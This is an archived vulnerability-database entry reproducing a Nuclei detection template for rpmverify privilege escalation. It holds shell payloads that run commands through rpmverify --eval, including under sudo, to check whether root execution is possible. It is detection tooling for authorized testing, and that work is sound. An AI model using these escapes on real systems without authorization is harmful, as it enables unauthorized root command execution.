---
title: 'privesc-rpmverify: rpmverify - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: rpmverify
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-rpmverify.yaml
biupoc_url: https://poc.biu.life/ti/uQWhzWcyXzoigPPnXdZhNmHBx1EuFpH0ebkcn94XcqNejFrr5ArpJKHkc7JyZeGuo269WviZjCU4GF9iGytEq5rx
references:
- https://gtfobins.org/gtfobins/rpmverify/
- https://github.com/GTFOBins/GTFOBins.github.io
- https://blog.ikuamike.io/posts/2021/package_managers_privesc/
- https://mygit.osfipin.com/release/139076779
- https://gtfobins.org/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-rpmverify.yaml
---

# privesc-rpmverify: rpmverify - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/uQWhzWcyXzoigPPnXdZhNmHBx1EuFpH0ebkcn94XcqNejFrr5ArpJKHkc7JyZeGuo269WviZjCU4GF9iGytEq5rx) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：rpmverify
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The rpmverify command is used to verify the integrity and authenticity of installed RPM packages on a Linux system. It checks the files in the installed packages against the information stored in the RPM database to detect any modifications or discrepancies. This helps ensure the security and stability of the system by identifying any unauthorized changes to the installed packages.

## PoC

```yaml
id: privesc-rpmverify

info:
  name: rpmverify - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    The rpmverify command is used to verify the integrity and authenticity of installed RPM packages on a Linux system. It checks the files in the installed packages against the information stored in the RPM database to detect any modifications or discrepancies. This helps ensure the security and stability of the system by identifying any unauthorized changes to the installed packages.
  reference:
    - https://gtfobins.github.io/gtfobins/rpmverify/
  metadata:
    verified: true
    max-request: 3
  tags: code,linux,rpmverify,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
      whoami

  - engine:
      - sh
      - bash
    source: |
      rpmverify --eval '%(whoami 1>&2)'

  - engine:
      - sh
      - bash
    source: |
      sudo rpmverify --eval '%(whoami 1>&2)'

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
        condition: or
# digest: 4b0a00483046022100a788526d96e52ff1cc3b258d770579cb7c114eae49babb2fac0c7651022a0463022100a1d63ea06bd3d9134854eeeba7417b3ee2af0150bccd9d351d69df47c6183075:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-rpmverify-rpmverify-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-rpmverify-rpmverify-privilege-escalation.yaml)


## 参考链接

- https://gtfobins.org/gtfobins/rpmverify/
- https://github.com/GTFOBins/GTFOBins.github.io
- https://blog.ikuamike.io/posts/2021/package_managers_privesc/
- https://mygit.osfipin.com/release/139076779
- https://gtfobins.org/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-rpmverify.yaml
